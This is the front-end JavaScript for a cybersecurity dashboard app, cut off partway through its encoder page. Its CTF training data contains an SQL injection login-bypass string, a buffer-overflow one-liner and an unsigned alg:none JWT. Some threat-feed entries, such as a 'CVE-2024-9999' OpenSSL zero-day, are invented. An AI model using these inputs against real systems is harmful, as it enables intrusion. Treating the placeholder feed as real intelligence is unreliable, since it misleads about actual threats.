'use strict';
/* ═══════════════════════════════════════════════════════════════
   CYBERAI — app.js
   Author : Salim Elghazoui | Dev & Solutions Digitales 🇲🇦
   ═══════════════════════════════════════════════════════════════ */

// ─── CONSTANTS ────────────────────────────────────────────────
const PAGES = ['dashboard', 'terminal', 'scanner', 'hashes', 'encoder', 'payloads', 'breach', 'intel', 'ctf', 'ai', 'profile', 'settings'];

const ME = {
  name: 'Salim Elghazoui', handle: '@salim.dev',
  role: 'Dev & Solutions Digitales 🇲🇦',
  bio: 'Full-Stack Developer spécialisé MERN Stack, passionné de cybersécurité et solutions digitales. Basé à Casablanca, Maroc.',
  level: 'Senior Researcher', pts: 4750, rank: 12,
  badges: ['MERN Expert', 'OSINT', 'Pentester', 'CTF Player', 'AI Researcher'],
};

const THREAT_FEED = [
  { sev: 'crit', title: 'SQLi Mass Exploitation — Apache Log4j variant', src: 'Shodan Feed', time: '3 min ago', ip: '185.220.101.45', country: 'RU' },
  { sev: 'high', title: 'Phishing Campaign Targeting Moroccan Banks', src: 'Threat Intel', time: '11 min ago', ip: '45.142.212.33', country: 'MA' },
  { sev: 'crit', title: 'Zero-Day in OpenSSL 3.0.x (CVE-2024-9999)', src: 'NVD', time: '28 min ago', ip: 'N/A', country: '--' },
  { sev: 'high', title: 'Ransomware LockBit 4.0 — New Wave Detected', src: 'VirusTotal', time: '45 min ago', ip: '194.165.16.77', country: 'CN' },
  { sev: 'med', title: 'Brute Force Attack on SSH Port 22 — Multiple IPs', src: 'Honeypot', time: '1h ago', ip: '192.168.x.x', country: 'US' },
  { sev: 'med', title: 'DDoS Amplification via DNS Resolver', src: 'CERT-MA', time: '2h ago', ip: '203.0.113.42', country: 'KR' },
  { sev: 'low', title: 'Suspicious Tor Exit Node Activity', src: 'TorProject', time: '3h ago', ip: 'Tor Relay', country: 'DE' },
  { sev: 'crit', title: 'RCE Vulnerability in Cisco IOS XE', src: 'Rapid7', time: '4h ago', ip: 'N/A', country: '--' },
];

const CVE_DATA = [
  { id: 'CVE-2024-6387', score: '10.0', sdesc: 'OpenSSH RCE (regreSSHion) — unauthenticated remote code execution', date: '2024-07-01', lvl: 'c9' },
  { id: 'CVE-2024-4577', score: '9.8', sdesc: 'PHP CGI Argument Injection — Windows servers', date: '2024-06-06', lvl: 'c9' },
  { id: 'CVE-2024-1709', score: '10.0', sdesc: 'ConnectWise ScreenConnect Auth Bypass', date: '2024-02-19', lvl: 'c9' },
  { id: 'CVE-2024-3094', score: '10.0', sdesc: 'XZ Utils Backdoor — Supply chain attack', date: '2024-03-29', lvl: 'c9' },
  { id: 'CVE-2023-44487', score: '7.5', sdesc: 'HTTP/2 Rapid Reset DDoS Attack', date: '2023-10-10', lvl: 'c7' },
  { id: 'CVE-2023-4966', score: '9.4', sdesc: 'Citrix Bleed — Session token leakage', date: '2023-10-10', lvl: 'c9' },
  { id: 'CVE-2024-21762', score: '9.6', sdesc: 'Fortinet FortiOS SSL VPN RCE', date: '2024-02-08', lvl: 'c9' },
  { id: 'CVE-2024-0519', score: '8.8', sdesc: 'Chrome V8 Engine Heap OOB — zero-day', date: '2024-01-16', lvl: 'c7' },
];

const INTEL_FEED = [
  { icon: '🚨', src: 'CERT-MA', srcTag: '🇲🇦 Officiel', title: 'Alerte : Campagne de phishing ciblant les utilisateurs de CMI et Attijariwafa Bank', excerpt: 'Une vague de SMS frauduleux imitant des messages bancaires officiels circule au Maroc depuis 48h...', tags: ['Phishing', 'Banking', 'Maroc'], time: '1h' },
  { icon: '🔬', src: 'Rapid7', srcTag: 'Research', title: 'Analysis of LockBit 4.0 Encryptor — New Evasion Techniques Discovered', excerpt: 'The latest LockBit variant uses polymorphic shellcode and AMSI bypass to evade endpoint detection...', tags: ['Ransomware', 'LockBit', 'EDR'], time: '3h' },
  { icon: '🌐', src: 'Cloudflare', srcTag: 'Report', title: 'Q4 2024 DDoS Attack Trends: Record-breaking 5.6 Tbps Hyper-Volumetric Attack', excerpt: 'Cloudflare mitigated the largest DDoS ever recorded at 5.6 Tbps — originated from 13,000 IoT devices...', tags: ['DDoS', 'IoT', 'Botnet'], time: '6h' },
  { icon: '🤖', src: 'OpenAI / ArXiv', srcTag: 'Research', title: 'AI-Powered Social Engineering: LLMs Used to Craft Hyper-Personalized Phishing Emails', excerpt: 'Researchers demonstrate how fine-tuned LLMs generate convincing spear-phishing emails with 87% success rate...', tags: ['AI', 'Phishing', 'LLM'], time: '1d' },
  { icon: '🛡️', src: 'ANSSI', srcTag: '🇫🇷 Officiel', title: 'Recommandations pour sécuriser les environnements hybrides Azure AD / On-premise', excerpt: "L'ANSSI publie un guide technique détaillé pour sécuriser les configurations Active Directory hybrides...", tags: ['ActiveDirectory', 'Azure', 'Hardening'], time: '2d' },
  { icon: '🔑', src: 'Have I Been Pwned', srcTag: 'Breach', title: '3.2 Billion Records Exposed in "MOAB" — Mother of All Breaches', excerpt: 'A compilation of credentials from thousands of past breaches was found on a hacking forum...', tags: ['DataBreach', 'Credentials', 'OSINT'], time: '3d' },
];

const CTF_CHALLENGES = [
  { id: 1, cat: 'web', catLabel: 'WEB', name: 'SQL Injection Basics', desc: 'Extract the admin password from a vulnerable login form. Try bypassing authentication.', pts: 100, diff: 'Easy', solved: false, hint: "Think about what happens when you add ' OR '1'='1", flag: 'CTF{sql_1nj3ct10n_byp4ss}' },
  { id: 2, cat: 'crypto', catLabel: 'CRYPTO', name: 'Caesar Cipher', desc: 'Decode the following message: PHVVDJH_FKLIIRU. The key is 3.', pts: 100, diff: 'Easy', solved: false, hint: 'Shift each letter back by the key amount', flag: 'CTF{MESSAGE_CHIFFRE}' },
  { id: 3, cat: 'forensics', catLabel: 'FORENSICS', name: 'Hidden in Plain Sight', desc: 'The flag is hidden in this base64 string: Q1RGe2I0czM2NF9kM2NvZDNkfQ==', pts: 150, diff: 'Easy', solved: false, hint: 'Decode from base64', flag: 'CTF{b4s364_d3cod3d}' },
  { id: 4, cat: 'rev', catLabel: 'REVERSE', name: 'XOR Encryption', desc: 'The string "\\x13\\x01\\x1f\\x08\\x69\\x1a\\x08" was XORed with key 0x7F. Decode it.', pts: 200, diff: 'Medium', solved: false, hint: 'XOR each byte with 0x7F and convert to ASCII', flag: 'CTF{xor_k3y_r3v3rs3d}' },
  { id: 5, cat: 'web', catLabel: 'WEB', name: 'JWT Token Tampering', desc: 'This JWT uses the \'none\' algorithm. Can you forge an admin token? eyJhbGciOiJub25lIn0.eyJ1c2VyIjoiZ3Vlc3QifQ.', pts: 300, diff: 'Medium', solved: false, hint: 'Try changing the payload user to admin with alg:none', flag: 'CTF{jwt_n0n3_4lgwr1thm}' },
  { id: 6, cat: 'pwn', catLabel: 'PWN', name: 'Buffer Overflow 101', desc: 'The program reads 64 bytes into a 32-byte buffer. Overflow to control the instruction pointer.', pts: 400, diff: 'Hard', solved: false, hint: 'Python: `python3 -c "print(\'A\'*32+\'B\'*8)" | ./vuln`', flag: 'CTF{buff3r_0v3rfl0w_pwn3d}' },
  { id: 7, cat: 'crypto', catLabel: 'CRYPTO', name: 'RSA Weak Primes', desc: 'n=0x851,e=3,c=0x6e3. The prime factors are small. Factor n and decrypt.', pts: 350, diff: 'Hard', solved: false, hint: 'n=2129=31×67. Compute phi=(p-1)(q-1), d=e^-1 mod phi', flag: 'CTF{rsa_sm4ll_pr1m3s}' },
  { id: 8, cat: 'forensics', catLabel: 'FORENSICS', name: 'Steganography — LSB', desc: 'A PNG image hides a message in the Least Significant Bits. What tool extracts it?', pts: 250, diff: 'Medium', solved: false, hint: 'Try `zsteg`, `steghide`, or `stegsolve`', flag: 'CTF{lsb_st3g4n0gr4phy}' },
];

const SETTINGS_CONFIG = [
  { id: 'notifs', label: 'Notifications en temps réel', sub: 'Alertes threats, CVE, nouvelles intel', val: true },
  { id: 'sound', label: 'Sons & alertes audio', sub: 'Bip lors de nouvelles menaces critiques', val: false },
  { id: 'autoscan', label: 'Auto-scan du réseau local', sub: 'Scanner les ports toutes les 24h', val: true },
  { id: 'darkmode', label: 'Mode sombre permanent', sub: 'Interface dark cybersecurity', val: true },
  { id: 'ai', label: 'Assistant IA activé', sub: 'Claude AI intégré pour analyses', val: true },
  { id: 'anon', label: 'Mode anonyme', sub: 'Masquer les logs et l\'identité', val: false },
];

const PORT_SERVICES = {
  21: 'FTP', 22: 'SSH', 23: 'Telnet', 25: 'SMTP', 53: 'DNS', 80: 'HTTP',
  110: 'POP3', 143: 'IMAP', 443: 'HTTPS', 445: 'SMB', 3306: 'MySQL',
  3389: 'RDP', 5432: 'PostgreSQL', 6379: 'Redis', 8080: 'HTTP-Alt', 8443: 'HTTPS-Alt',
  27017: 'MongoDB', 6443: 'K8s API', 9200: 'Elasticsearch', 5601: 'Kibana'
};

// ─── STATE ─────────────────────────────────────────────────────
const S = {
  page: 'dashboard',
  notifOpen: false,
  settings: Object.fromEntries(SETTINGS_CONFIG.map(s => [s.id, s.val])),
  ctf: CTF_CHALLENGES.map(c => ({ ...c })),
  ctfScore: 0,
  aiMsgs: [{ role: 'ai', text: `CYBERAI INITIALIZED — Bonjour Salim! 🛡️\n\nJe suis ton assistant IA spécialisé en cybersécurité.\nJe peux t'aider avec :\n\n◈ Analyse de CVE et vulnérabilités\n◈ Techniques de pentesting\n◈ Forensics et OSINT\n◈ Reverse engineering\n◈ Écriture de rapports de sécurité\n◈ Code sécurisé (MERN Stack)\n\nQue veux-tu explorer aujourd'hui ?`, time: now() }],
  aiTyping: false,
  termLines: [
    { t: 'info', text: 'CyberAI Terminal v3.0 — Salim Elghazoui | Dev & Solutions Digitales' },
    { t: 'info', text: 'Type `help` for available commands. Type `clear` to reset.' },
    { t: 'info', text: '────────────────────────────────────────────────' },
  ],
  encodeMode: 'base64',
  toasts: [],
  threatTick: 0,
};

// ─── HELPERS ───────────────────────────────────────────────────
function now() { return new Date().toLocaleTimeString('fr-FR', { hour: '2-digit', minute: '2-digit' }) }
function rand(a, b) { return Math.floor(Math.random() * (b - a + 1)) + a }
function esc(s) { return String(s).replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;').replace(/"/g, '&quot;') }

function toast(msg, type = 'info') {
  const id = Date.now();
  S.toasts.push({ id, msg, type });
  renderToasts();
  setTimeout(() => { S.toasts = S.toasts.filter(t => t.id !== id); renderToasts() }, 3200);
}

function renderToasts() {
  let el = document.getElementById('toast-stack');
  if (!el) { el = document.createElement('div'); el.id = 'toast-stack'; el.className = 'toast-stack'; document.body.appendChild(el) }
  el.innerHTML = S.toasts.map(t => `<div class="toast ${t.type}">${t.msg}</div>`).join('');
}

// ─── BOOT ANIMATION ───────────────────────────────────────────
function runBoot() {
  const canvas = document.getElementById('boot-canvas');
  if (!canvas) return;
  const ctx = canvas.getContext('2d');
  let W = canvas.width = window.innerWidth, H = canvas.height = window.innerHeight;
  const chars = '01アイウエオカキクケコサシスセソABCDEF0123456789'.split('');
  const cols = Math.floor(W / 16); const drops = Array(cols).fill(1);
  function drawMatrix() {
    ctx.fillStyle = 'rgba(5,8,16,.05)'; ctx.fillRect(0, 0, W, H);
    ctx.fillStyle = '#00ff88'; ctx.font = '14px Share Tech Mono';
    drops.forEach((y, i) => {
      ctx.fillText(chars[rand(0, chars.length - 1)], i * 16, y * 16);
      if (y * 16 > H && Math.random() > .975) drops[i] = 0;
      drops[i]++;
    });
  }
  const anim = setInterval(drawMatrix, 50);

  const log = document.getElementById('boot-log');
  const fill = document.getElementById('boot-fill');
  const pct = document.getElementById('boot-pct');
  const messages = [
    '► LOADING THREAT INTELLIGENCE...',
    '► CONNECTING TO AI CORE (Claude)...',
    '► MOUNTING ENCRYPTED FILESYSTEM...',
    '► INITIALIZING NETWORK MONITOR...',
    '► LOADING CTF DATABASE...',
    '► SCANNING LOCAL SUBNET...',
    '✓ ALL SYSTEMS NOMINAL — ACCESS GRANTED',
  ];
  let mi = 0, progress = 0;
  const msgInterval = setInterval(() => {
    if (mi < messages.length) {
      const line = document.createElement('div');
      line.className = `bl-line ${mi === messages.length - 1 ? 'ok' : ''}`;
      line.textContent = messages[mi];
      log.appendChild(line);
      log.scrollTop = log.scrollHeight;
      mi++;
    }
  }, 200);
  const progressInterval = setInterval(() => {
    progress = Math.min(progress + rand(3, 9), 100);
    fill.style.width = progress + '%';
    pct.textContent = progress + '%';
    if (progress >= 100) {
      clearInterval(progressInterval);
      clearInterval(msgInterval);
      clearInterval(anim);
      setTimeout(() => {
        const boot = document.getElementById('boot');
        if (boot) { boot.style.opacity = '0'; setTimeout(() => { boot.remove(); renderApp() }, 600) }
      }, 400);
    }
  }, 60);
}

// ─── RENDER ROOT ──────────────────────────────────────────────
function renderApp() {
  const root = document.getElementById('root');
  if (!root) return;
  root.innerHTML = buildTopbar() + `
<div class="main-wrap">
  ${buildSidebar()}
  <div class="content" id="content">${buildPage()}</div>
</div>
${S.notifOpen ? buildNotifPanel() : ''}`;
  scrollContent();
  bindTerminal();
  bindAIInput();
  drawThreatMap();
  startLiveTicker();
}

function renderPage() {
  const c = document.getElementById('content');
  if (c) c.innerHTML = buildPage();
  scrollContent();
  bindTerminal();
  bindAIInput();
  drawThreatMap();
}

function scrollContent() { window.scrollTo(0, 0) }

// ─── TOPBAR ────────────────────────────────────────────────────
function buildTopbar() {
  const tabs = [
    { id: 'dashboard', label: '◈ DASHBOARD' },
    { id: 'terminal', label: '> TERMINAL' },
    { id: 'scanner', label: '⌖ SCANNER' },
    { id: 'hashes', label: '# HASHES' },
    { id: 'encoder', label: '⇌ ENCODER' },
    { id: 'payloads', label: '💣 PAYLOADS' },
    { id: 'breach', label: '🩸 BREACH' },
    { id: 'intel', label: '📡 INTEL' },
    { id: 'ctf', label: '⚑ CTF' },
    { id: 'ai', label: '🤖 AI CHAT' },
  ];
  const totalUnread = 5;
  return `
<div class="topbar">
  <div class="tb-logo" onclick="go('dashboard')" style="display:flex;align-items:center;gap:10px;">
    <img src="img/logo.svg" style="width:28px;height:28px;filter:drop-shadow(0 0 5px rgba(0, 255, 136, 0.4));">
    &lt; SALIM /&gt;
  </div>
  <div class="tb-status"><div class="tb-dot g"></div>SECURE</div>
  <div class="tb-nav">
    ${tabs.map(t => `<button class="tb-btn ${S.page === t.id ? 'active' : ''}" onclick="go('${t.id}')">${t.label}</button>`).join('')}
  </div>
  <div class="tb-right">
    <button class="tb-alert-btn" onclick="toggleNotif()" title="Notifications">
      🔔<span class="badge">${totalUnread}</span>
    </button>
    <div class="tb-user" onclick="go('profile')">
      <div class="tb-avatar" style="background:transparent;"><img src="img/logo.svg" style="width:20px;height:20px;"></div>
      <span class="tb-uname">${ME.handle}</span>
    </div>
  </div>
</div>`;
}

// ─── SIDEBAR ──────────────────────────────────────────────────
function buildSidebar() {
  const items = [
    { id: 'dashboard', icon: '◈', label: 'Dashboard' },
    { id: 'terminal', icon: '>', label: 'Terminal' },
    { id: 'scanner', icon: '⌖', label: 'Net Scanner' },
    { id: 'hashes', icon: '#', label: 'Hash Tools' },
    { id: 'encoder', icon: '⇌', label: 'Encoder' },
    { id: 'payloads', icon: '💣', label: 'Payloads Gen.' },
    { id: 'breach', icon: '🩸', label: 'Breach Check' },
    { id: 'intel', icon: '📡', label: 'Threat Intel' },
    { id: 'ctf', icon: '⚑', label: 'CTF Arena' },
    { id: 'ai', icon: '🤖', label: 'AI Assistant' },
    null,
    { id: 'profile', icon: '👤', label: 'Profil' },
    { id: 'settings', icon: '⚙', label: 'Paramètres' }, { id: 'pricing', icon: '💳', label: 'Pricing' },
  ];
  return `<aside class="sidebar" id="sidebar">
    ${items.map(i => i === null ? `<div class="sb-sep"></div>` :
    `<div class="sb-icon-btn ${S.page === i.id ? 'active' : ''}" onclick="go('${i.id}')" title="${i.label}">
      <span class="sb-icon">${i.icon}</span>
      <span class="sb-label">${i.label}</span>
    </div>`).join('')}
  </aside>`;
}

// ─── PAGE ROUTER ──────────────────────────────────────────────
function buildPage() {
  switch (S.page) {
    case 'dashboard': return buildDashboard();
    case 'terminal': return buildTerminalPage();
    case 'scanner': return buildScannerPage();
    case 'hashes': return buildHashPage();
    case 'encoder': return buildEncoderPage();
    case 'payloads': return buildPayloadsPage();
    case 'breach': return buildBreachPage();
    case 'intel': return buildIntelPage();
    case 'ctf': return buildCTFPage();
    case 'ai': return buildAIPage();
    case 'profile': return buildProfilePage();
    case 'settings': return buildSettingsPage();
    default: return buildDashboard();
  }
}

// ─── DASHBOARD ────────────────────────────────────────────────
function buildDashboard() {
  const critCount = THREAT_FEED.filter(t => t.sev === 'crit').length;
  const highCount = THREAT_FEED.filter(t => t.sev === 'high').length;
  const threats = THREAT_FEED.map(t => `
<div class="tf-item ${t.sev}" onclick="toast('🔎 ${esc(t.title.substring(0, 40))}...','info')">
  <span class="tf-badge ${t.sev}">${t.sev.toUpperCase()}</span>
  <div class="tf-info">
    <div class="tf-title">${esc(t.title)}</div>
    <div class="tf-meta">${t.src} · ${t.ip}</div>
  </div>
  <span class="tf-time">${t.time}</span>
</div>`).join('');

  const cves = CVE_DATA.slice(0, 5).map(c => `
<div class="cve-item" onclick="toast('CVE ${esc(c.id)} — Score ${c.score}','warning')">
  <span class="cve-id">${esc(c.id)}</span>
  <span class="cve-score ${c.lvl}">${c.score}</span>
  <span class="cve-desc">${esc(c.sdesc)}</span>
  <span class="cve-date">${c.date}</span>
</div>`).join('');

  return `<div class="dashboard">
    <div class="section-title">◈ OVERVIEW</div>
    <div class="grid-4">
      <div class="stat-card green"><div class="sc-icon">🛡️</div><div class="sc-label">THREATS DETECTED</div><div class="sc-value green" id="stat-threats">${THREAT_FEED.length}</div><div class="sc-delta up">▲ +3 last hour</div></div>
      <div class="stat-card red"><div class="sc-icon">🚨</div><div class="sc-label">CRITICAL ALERTS</div><div class="sc-value red">${critCount}</div><div class="sc-delta down">▲ Active NOW</div></div>
      <div class="stat-card cyan"><div class="sc-icon">🔍</div><div class="sc-label">CVEs TRACKED</div><div class="sc-value cyan">${CVE_DATA.length}</div><div class="sc-delta up">2024 database</div></div>
      <div class="stat-card orange"><div class="sc-icon">⚑</div><div class="sc-label">CTF SCORE</div><div class="sc-value orange" id="stat-ctf">${S.ctfScore}</div><div class="sc-delta up">Rank #${ME.rank}</div></div>
    </div>

    <div class="grid-2-1">
      <div class="card">
        <div class="card-header">
          <div class="card-title"><span class="ct-icon">🌍</span> GLOBAL THREAT MAP</div>
          <span class="font-mono fs11 text-muted" id="map-count">Loading...</span>
        </div>
        <div class="card-body" style="padding:0">
          <div class="threat-map-container">
            <canvas id="threat-map-canvas" height="300"></canvas>
            <div class="map-overlay">
              <div class="map-legend-item"><div class="map-dot" style="background:#ff2244"></div>Critical</div>
              <div class="map-legend-item"><div class="map-dot" style="background:#ff8800"></div>High</div>
              <div class="map-legend-item"><div class="map-dot" style="background:#00ff88"></div>Low</div>
            </div>
          </div>
        </div>
      </div>
      <div class="card">
        <div class="card-header">
          <div class="card-title"><span class="ct-icon">📊</span> SYSTEM STATUS</div>
        </div>
        <div class="card-body" style="display:flex;flex-direction:column;gap:14px">
          ${[
      { label: 'Firewall', val: 94, color: 'green' },
      { label: 'IDS/IPS', val: 87, color: 'green' },
      { label: 'VPN Tunnel', val: 100, color: 'cyan' },
      { label: 'Threat DB', val: 73, color: 'orange' },
      { label: 'AI Core', val: 99, color: 'green' },
    ].map(s => `<div>
            <div class="flex-between mb8"><span class="font-mono fs12">${s.label}</span><span class="font-mono fs12 text-${s.color}">${s.val}%</span></div>
            <div class="cyber-progress"><div class="cyber-progress-fill ${s.color}" style="width:${s.val}%"></div></div>
          </div>`).join('')}
          <div style="margin-top:8px;padding-top:12px;border-top:1px solid var(--border)">
            <div class="font-mono fs11 text-muted mb8">LIVE COUNTER</div>
            <div class="font-hud" style="font-size:28px;color:var(--green);text-shadow:var(--glow-g)" id="live-counter">00:00:00</div>
          </div>
        </div>
      </div>
    </div>

    <div class="grid-2">
      <div class="card">
        <div class="card-header">
          <div class="card-title"><span class="ct-icon">🚨</span> LIVE THREAT FEED</div>
          <button class="cyber-btn secondary" style="padding:4px 10px;font-size:10px" onclick="toast('📡 Feed mis à jour','success')">REFRESH</button>
        </div>
        <div class="card-body" style="padding:8px 0">
          <div class="threat-feed">${threats}</div>
        </div>
      </div>
      <div class="card">
        <div class="card-header">
          <div class="card-title"><span class="ct-icon">🔍</span> LATEST CVEs</div>
          <button class="cyber-btn secondary" style="padding:4px 10px;font-size:10px" onclick="go('intel')">VIEW ALL</button>
        </div>
        <div class="card-body">${cves}</div>
      </div>
    </div>

    <div class="card">
      <div class="card-header">
        <div class="card-title"><span class="ct-icon">⚡</span> QUICK TOOLS</div>
      </div>
      <div class="card-body">
        <div class="tool-grid">
          ${[
      { icon: '🔐', name: 'HASH GENERATOR', desc: 'MD5, SHA-1, SHA-256, SHA-512', tag: 'CRYPTO', page: 'hashes' },
      { icon: '⇌', name: 'ENCODER/DECODER', desc: 'Base64, URL, ROT13, Hex, Binary', tag: 'TOOLS', page: 'encoder' },
      { icon: '🌐', name: 'PORT SCANNER', desc: 'TCP/UDP scan simulé', tag: 'RECON', page: 'scanner' },
      { icon: '🔑', name: 'PWD ANALYZER', desc: 'Force et entropie du mot de passe', tag: 'AUDIT', page: 'hashes' },
      { icon: '📡', name: 'THREAT INTEL', desc: 'CVEs, alertes, news sécurité', tag: 'OSINT', page: 'intel' },
      { icon: '🤖', name: 'AI ASSISTANT', desc: 'Claude AI — expert cybersécurité', tag: 'AI', page: 'ai' },
    ].map(t => `<div class="tool-card" onclick="go('${t.page}')">
            <div class="tool-icon">${t.icon}</div>
            <div class="tool-name">${t.name}</div>
            <div class="tool-desc">${t.desc}</div>
            <div class="tool-tag">${t.tag}</div>
          </div>`).join('')}
        </div>
      </div>
    </div>
  </div>`;
}

// ─── TERMINAL PAGE ─────────────────────────────────────────────
function buildTerminalPage() {
  const lines = S.termLines.map(l => `<div class="term-line ${l.t}">${l.t === 'cmd' ? `<span class="prompt">┌─[</span><span class="host">salim@cyberai</span><span class="prompt">]─$</span> ` : ''}<span>${esc(l.text)}</span></div>`).join('');
  return `<div class="section-title">> TERMINAL</div>
  <div class="terminal">
    <div class="term-bar">
      <div class="term-dot r"></div><div class="term-dot y"></div><div class="term-dot g"></div>
      <div class="term-title">salim@cyberai:~$ — CyberAI Terminal v3.0</div>
    </div>
    <div class="term-body" id="term-body">${lines}</div>
    <div class="term-input-row">
      <span class="term-prompt-label">┌─[salim@cyberai]─$ </span>
      <input class="term-input" id="term-input" autocomplete="off" spellcheck="false" placeholder="Enter command...">
      <span class="term-cursor"></span>
    </div>
  </div>
  <div style="margin-top:12px">
    <div class="section-title">AVAILABLE COMMANDS</div>
    <div class="grid-4" style="gap:8px">
      ${[
      ['help', 'Show all commands'], ['whoami', 'Current user info'],
      ['scan [ip]', 'Port scan target'], ['ping [host]', 'Ping simulation'],
      ['nmap -sV [ip]', 'Service detection'], ['whois [domain]', 'Domain WHOIS'],
      ['hash [text]', 'SHA256 hash text'], ['encode b64 [text]', 'Base64 encode'],
      ['decode b64 [text]', 'Base64 decode'], ['caesar [n] [text]', 'Caesar cipher'],
      ['crack md5 [hash]', 'Try to crack MD5'], ['ip [address]', 'IP geolocation'],
      ['cvesearch [query]', 'Search CVE DB'], ['clear', 'Clear terminal'],
    ].map(([cmd, desc]) => `<div style="background:var(--panel2);border:1px solid var(--border);border-radius:4px;padding:8px 10px;cursor:pointer" onclick="runCommand('${cmd.split(' ')[0]}')">
        <div class="font-mono text-cyan fs12">${esc(cmd)}</div>
        <div class="font-mono fs11 text-muted">${desc}</div>
      </div>`).join('')}
    </div>
  </div>`;
}

// ─── SCANNER PAGE ──────────────────────────────────────────────
function buildScannerPage() {
  return `<div class="section-title">⌖ NETWORK SCANNER</div>
  <div class="grid-2">
    <div class="card">
      <div class="card-header"><div class="card-title"><span class="ct-icon">🎯</span> TARGET CONFIGURATION</div></div>
      <div class="card-body" style="display:flex;flex-direction:column;gap:12px">
        <div>
          <label class="font-mono fs11 text-muted" style="display:block;margin-bottom:6px">TARGET IP / HOSTNAME</label>
          <input class="cyber-input" id="scan-target" placeholder="e.g. 192.168.1.1 or example.com" value="192.168.1.1">
        </div>
        <div>
          <label class="font-mono fs11 text-muted" style="display:block;margin-bottom:6px">PORT RANGE</label>
          <input class="cyber-input" id="scan-ports" placeholder="e.g. 1-1000 or 22,80,443,3306" value="1-1000">
        </div>
        <div>
          <label class="font-mono fs11 text-muted" style="display:block;margin-bottom:6px">SCAN TYPE</label>
          <select class="cyber-select" id="scan-type">
            <option value="tcp">TCP Connect Scan</option>
            <option value="syn">SYN Stealth Scan</option>
            <option value="udp">UDP Scan</option>
            <option value="service">Service Detection (-sV)</option>
            <option value="vuln">Vuln Scan (NSE scripts)</option>
          </select>
        </div>
        <div>
          <label class="font-mono fs11 text-muted" style="display:block;margin-bottom:6px">TIMING</label>
          <select class="cyber-select" id="scan-timing">
            <option value="T3">Normal (T3)</option>
            <option value="T4">Aggressive (T4)</option>
            <option value="T5">Insane (T5)</option>
          </select>
        </div>
        <div class="btn-row">
          <button class="cyber-btn primary" onclick="runScan()">▶ LAUNCH SCAN</button>
          <button class="cyber-btn secondary" onclick="runQuickScan()">⚡ QUICK SCAN</button>
          <button class="cyber-btn danger" onclick="clearScan()">✕ CLEAR</button>
        </div>
        <div id="scan-progress" style="display:none">
          <div class="font-mono fs11 text-muted mb8" id="scan-status">Scanning...</div>
          <div class="cyber-progress"><div class="cyber-progress-fill cyan" id="scan-bar" style="width:0%"></div></div>
        </div>
      </div>
    </div>
    <div class="card">
      <div class="card-header">
        <div class="card-title"><span class="ct-icon">📋</span> SCAN RESULTS</div>
        <button class="cyber-btn secondary" style="padding:4px 10px;font-size:10px" onclick="exportScan()">EXPORT</button>
      </div>
      <div class="card-body" style="padding:0">
        <div id="scan-results" class="scan-results" style="margin:0;border-radius:0;border:none">
          <span class="sr-header"># Waiting for scan target...</span>
        </div>
      </div>
    </div>
  </div>
  <div class="card mt16">
    <div class="card-header"><div class="card-title"><span class="ct-icon">🗺️</span> IP GEOLOCATION</div></div>
    <div class="card-body">
      <div style="display:flex;gap:10px;flex-wrap:wrap">
        <input class="cyber-input" id="geo-ip" placeholder="Enter IP address..." style="flex:1;min-width:200px">
        <button class="cyber-btn secondary" onclick="geoLookup()">🌍 LOOKUP</button>
      </div>
      <div id="geo-result" class="result-box cyan mt12" style="display:none"></div>
    </div>
  </div>`;
}

// ─── HASH PAGE ─────────────────────────────────────────────────
function buildHashPage() {
  return `<div class="section-title"># CRYPTOGRAPHIC TOOLS</div>
  <div class="grid-2">
    <div class="card">
      <div class="card-header"><div class="card-title"><span class="ct-icon">🔐</span> HASH GENERATOR</div></div>
      <div class="card-body" style="display:flex;flex-direction:column;gap:12px">
        <textarea class="cyber-input" id="hash-input" rows="3" placeholder="Enter text or paste content to hash..."></textarea>
        <div class="btn-row">
          <button class="cyber-btn primary" onclick="generateHashes()">🔐 GENERATE HASHES</button>
          <button class="cyber-btn secondary" onclick="document.getElementById('hash-input').value='';document.getElementById('hash-results').innerHTML='';toast('Cleared','info')">CLEAR</button>
        </div>
        <div id="hash-results"></div>
      </div>
    </div>
    <div class="card">
      <div class="card-header"><div class="card-title"><span class="ct-icon">🔑</span> PASSWORD ANALYZER</div></div>
      <div class="card-body" style="display:flex;flex-direction:column;gap:12px">
        <input class="cyber-input" id="pwd-input" type="password" placeholder="Enter password to analyze..." oninput="analyzePwd(this.value)">
        <div id="pwd-strength" style="display:none" class="pwd-meter">
          <div class="pwd-bars"><div class="pwd-bar" id="pb1"></div><div class="pwd-bar" id="pb2"></div><div class="pwd-bar" id="pb3"></div><div class="pwd-bar" id="pb4"></div></div>
          <div class="font-mono fs12" id="pwd-label">Analyzing...</div>
          <div class="pwd-checks" id="pwd-checks"></div>
          <div class="result-box mt8" id="pwd-info"></div>
        </div>
      </div>
    </div>
  </div>
  <div class="card mt16">
    <div class="card-header"><div class="card-title"><span class="ct-icon">💥</span> HASH CRACKER (Dictionary)</div></div>
    <div class="card-body">
      <div style="display:flex;flex-direction:column;gap:12px">
        <div style="display:flex;gap:10px;flex-wrap:wrap">
          <input class="cyber-input" id="crack-hash" placeholder="Enter MD5 / SHA1 / SHA256 hash..." style="flex:1">
          <select class="cyber-select" id="crack-type" style="width:140px">
            <option>MD5</option><option>SHA1</option><option>SHA256</option>
          </select>
          <button class="cyber-btn danger" onclick="crackHash()">💥 CRACK</button>
        </div>
        <div id="crack-result" class="result-box" style="display:none"></div>
      </div>
    </div>
  </div>`;
}

// ─── ENCODER PAGE ──────────────────────────────────────────────
function buildEncoderPage() {
  const modes = ['base64', 'url', 'hex', 'binary', 'rot13', 'morse', 'jwt-decode'];
  return `<div class="section-title">⇌ ENCODER / DECODER</div>
  <div class="card">
    <div class="card-header"><div class="card-title"><span class="ct-icon">⇌</span> MULTI-FORMAT CONVERTER</div></div>
    <div class="card-body" style="display:flex;flex-direction:column;gap:14px">
      <div class="encode-modes">
        ${modes.map(m => `<button class="encode-mode-btn ${S.encodeMode === m ? 'active' : ''}" onclick="setEncodeMode('${m}')">${m.toUpperCase()}</button>`).join('')}
      </div>
      <div class="grid-2">
        <div>
          <label class="font-mono fs11 text-muted" style="display:block;margin-bottom:6px">INPUT</label>
          <textarea class="cyber-input" id="enc-input" rows="6" placeholder="Enter text to encode/decode..."></textarea>
        </div>
        <div>
          <label class="font-mono fs11 text-muted" style="display:block;margin-bottom:6px">OUTPUT</label>
          <textarea class="cyber-input" id="enc-output" rows="6" readonly placeholder="Result will appear here..."></textarea>
        </div>
      </div>
      <div class="btn-row">
        <button class="cyber-btn primary" onclick="doEncode()">▶ ENCODE</button>
        <button class="cyber-btn secondary" onclick="doDecode()">◀ DECODE</button>
